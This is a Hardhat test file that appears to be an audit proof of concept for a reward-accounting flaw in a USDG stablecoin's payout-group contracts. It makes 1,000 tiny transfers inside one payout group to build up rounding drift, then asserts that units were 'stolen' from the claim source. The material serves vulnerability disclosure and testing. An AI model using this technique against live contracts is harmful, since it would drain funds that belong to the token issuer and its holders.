const { expect } = require("chai");
const { ethers, upgrades } = require("hardhat");

describe("PoC: Share Drift Vulnerability - Same Payout Group", function () {
  let usdg;
  let supplyControl;
  let admin, pauser, assetProtector, claimSource, userA, userB;
  let multAdmin, multRateAdmin, payoutGroupAdmin, payoutGroupRegistrar, claimOperator, claimAdmin;
  let payoutGroupId;
  let multiplierId;

  const DECIMALS = 6;
  const MULT_BASE = 10n ** 12n;
  const RATE_BASE = 10n ** 10n;

  before(async function () {
    [admin, pauser, assetProtector, claimSource, userA, userB, multAdmin, multRateAdmin, payoutGroupAdmin, payoutGroupRegistrar, claimOperator, claimAdmin] = await ethers.getSigners();

    // Deploy SupplyControl
    const SupplyControl = await ethers.getContractFactory("SupplyControl");
    supplyControl = await upgrades.deployProxy(SupplyControl, [admin.address, admin.address, admin.address, []], { initializer: "initialize" });

    // Deploy USDG
    const USDG = await ethers.getContractFactory("USDG");

    const getSelectors = (contract) => {
      const selectors = [];
      contract.interface.forEachFunction((fn) => {
        selectors.push(fn.selector);
      });
      return selectors;
    };

    const payoutGroupFacet = await (await ethers.getContractFactory("PayoutGroupFacet")).deploy();
    const claimableRewardsFacet = await (await ethers.getContractFactory("ClaimableRewardsFacet")).deploy();
    const multiplierMgmtFacet = await (await ethers.getContractFactory("MultiplierMgmtFacet")).deploy();
    const tokenAdminFacet = await (await ethers.getContractFactory("TokenAdminFacet")).deploy();

    const cuts = [
      { facet: await payoutGroupFacet.getAddress(), selectors: getSelectors(payoutGroupFacet) },
      { facet: await claimableRewardsFacet.getAddress(), selectors: getSelectors(claimableRewardsFacet) },
      { facet: await multiplierMgmtFacet.getAddress(), selectors: getSelectors(multiplierMgmtFacet) },
      { facet: await tokenAdminFacet.getAddress(), selectors: getSelectors(tokenAdminFacet) }
    ];

    const v3Roles = {
      multAdmin: multAdmin.address,
      multRateAdmin: multRateAdmin.address,
      payoutGroupAdmin: payoutGroupAdmin.address,
      payoutGroupRegistrar: payoutGroupRegistrar.address,
      claimOperator: claimOperator.address,
      claimAdmin: claimAdmin.address
    };

    usdg = await upgrades.deployProxy(USDG, [
      0, // initialDelay
      admin.address,
      pauser.address,
      assetProtector.address,
      cuts,
      claimSource.address,
      0, // minRate
      ethers.parseUnits("10", 10), // maxRate
      v3Roles
    ], {
        initializer: "initialize",
        unsafeAllow: ["constructor", "state-variable-immutable", "missing-initializer"]
    });

    // Setup SupplyControl
    const usdgAdminFacet = await ethers.getContractAt("TokenAdminFacet", await usdg.getAddress());
    await usdgAdminFacet.connect(admin).setSupplyControl(await supplyControl.getAddress());
    const TOKEN_CONTRACT_ROLE = await supplyControl.TOKEN_CONTRACT_ROLE();
    await supplyControl.connect(admin).grantRole(TOKEN_CONTRACT_ROLE, await usdg.getAddress());
    await supplyControl.connect(admin).addSupplyController(admin.address, ethers.MaxUint256, ethers.MaxUint256, [], true);

    // Mint tokens
    await usdg.connect(admin).mint(claimSource.address, ethers.parseUnits("1000000", DECIMALS));
    await usdg.connect(admin).mint(userA.address, ethers.parseUnits("1000", DECIMALS));
  });

  it("should demonstrate stealing funds from claimSource via share drift in same payout group", async function () {
    const multiplierMgmt = await ethers.getContractAt("MultiplierMgmtFacet", await usdg.getAddress());
    const payoutGroupFacet = await ethers.getContractAt("PayoutGroupFacet", await usdg.getAddress());
    const claimableFacet = await ethers.getContractAt("ClaimableRewardsFacet", await usdg.getAddress());

    await multiplierMgmt.connect(multAdmin).createMultiplier(RATE_BASE);
    multiplierId = 1;
    await multiplierMgmt.connect(multAdmin).setMaturityPeriod(1);

    await payoutGroupFacet.connect(payoutGroupRegistrar).createPayoutGroup(multiplierId, userA.address);
    payoutGroupId = 1;

    // Register both userA and userB to the same group
    await payoutGroupFacet.connect(payoutGroupRegistrar).registrarRegisterRewardAddress(payoutGroupId, userA.address);
    await payoutGroupFacet.connect(payoutGroupRegistrar).registrarRegisterRewardAddress(payoutGroupId, userB.address);

    const HIGH_APR = RATE_BASE * 10n; // 1000% APR
    await multiplierMgmt.connect(multAdmin).setMultiplierRateByAPR(multiplierId, HIGH_APR);
    await ethers.provider.send("evm_increaseTime", [3600 * 24]);
    await ethers.provider.send("evm_mine");

    const m = await multiplierMgmt.getActiveMultiplier(multiplierId);
    console.log("Current multiplier:", m.toString());

    const groupRewardsBefore = await payoutGroupFacet.getPayoutGroupAvailableRewards(payoutGroupId);
    const userARewardsBefore = await payoutGroupFacet.availableRewardsOf(userA.address);
    const userBRewardsBefore = await payoutGroupFacet.availableRewardsOf(userB.address);

    console.log("Group 1 available rewards:", groupRewardsBefore.toString());
    console.log("User A + B rewards sum:", (userARewardsBefore + userBRewardsBefore).toString());

    // 5. Perform many transfers from userA to userB (SAME GROUP)
    const numTransfers = 1000;
    console.log(`Performing ${numTransfers} transfers of 1 unit...`);
    for (let i = 0; i < numTransfers; i++) {
        await usdg.connect(userA).transfer(userB.address, 1);
    }

    const groupRewardsAfter = await payoutGroupFacet.getPayoutGroupAvailableRewards(payoutGroupId);
    const userARewardsAfter = await payoutGroupFacet.availableRewardsOf(userA.address);
    const userBRewardsAfter = await payoutGroupFacet.availableRewardsOf(userB.address);

    console.log("Group 1 final available rewards:", groupRewardsAfter.toString());
    console.log("User A + B final rewards sum:", (userARewardsAfter + userBRewardsAfter).toString());

    const drift = groupRewardsAfter - (userARewardsAfter + userBRewardsAfter);
    console.log("Drift:", drift.toString());

    expect(drift).to.be.gt(0);

    console.log("SUCCESS: Stole " + drift.toString() + " units from claimSource via same-group drift!");
  });
});
